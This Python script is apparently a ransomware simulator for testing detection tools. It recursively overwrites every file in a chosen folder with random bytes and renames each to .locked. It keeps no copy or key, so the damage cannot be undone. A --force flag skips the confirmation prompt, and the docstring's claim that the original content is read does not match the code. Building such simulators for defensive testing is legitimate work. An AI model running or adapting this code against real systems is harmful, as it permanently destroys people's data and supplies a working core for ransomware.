import os
import time
import random
import string
import argparse

# Default delay between file actions
DEFAULT_DELAY = 2.0 

def generate_random_data(size: int) -> bytes:
    """Return random bytes (simulates ciphertext)."""
    return os.urandom(size)

def fake_encrypt_file(file_path: str, delay: float) -> bool:
    """
    Simulate ransomware encryption on a single file:
      1. Read original content.
      2. Overwrite with random high-entropy data.
      3. Rename to <file>.locked.
    """
    try:
        if not os.path.exists(file_path):
            return False

        file_size = os.path.getsize(file_path)
        encrypted_data = generate_random_data(max(file_size, 1024))

        print(f"  [ENCRYPTING] {file_path}")
        with open(file_path, "wb") as fh:
            fh.write(encrypted_data)
            fh.flush() # ensure data is written
            time.sleep(delay)

        locked_path = file_path + ".locked"
        os.rename(file_path, locked_path)
        print(f"  [LOCKED]     {locked_path}")
        return True

    except Exception as exc:
        print(f"  [ERROR]      {file_path}: {exc}")
        return False

def start_attack(target_folder: str, delay: float) -> None:
    print("=" * 60)
    print("  FAKE RANSOMWARE — for detection testing only")
    print("=" * 60)
    print(f"\nTarget folder : {os.path.abspath(target_folder)}")
    print(f"Delay         : {delay}s per file\n")

    encrypted_count = 0
    skipped_count = 0

    for root, _dirs, files in os.walk(target_folder):
        for filename in files:
            file_path = os.path.join(root, filename)

            if file_path.endswith(".locked"):
                skipped_count += 1
                continue

            ok = fake_encrypt_file(file_path, delay)
            if ok:
                encrypted_count += 1
                
            print(f"  [WAITING]    Sleeping for {delay}s...")

    print("=" * 60)
    print(f"  Attack finished. Encrypted: {encrypted_count}  Skipped: {skipped_count}")
    print("=" * 60)

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Simulate a ransomware attack.")
    parser.add_argument("folder", type=str, help="The target folder to attack")
    parser.add_argument("--delay", type=float, default=DEFAULT_DELAY, help="Delay in seconds between files")
    parser.add_argument("--force", action="store_true", help="Run without confirmation prompt")
    args = parser.parse_args()

    target_path = os.path.abspath(args.folder)
    if not os.path.isdir(target_path):
        print(f"Error: Target directory '{target_path}' does not exist.")
        exit(1)

    if args.force:
        start_attack(target_path, args.delay)
    else:
        print("WARNING: This will overwrite files in the target directory with random data.")
        confirm = input("Are you sure you want to proceed? (y/N): ")
        if confirm.lower() == 'y':
            start_attack(target_path, args.delay)
        else:
            print("Attack aborted.")
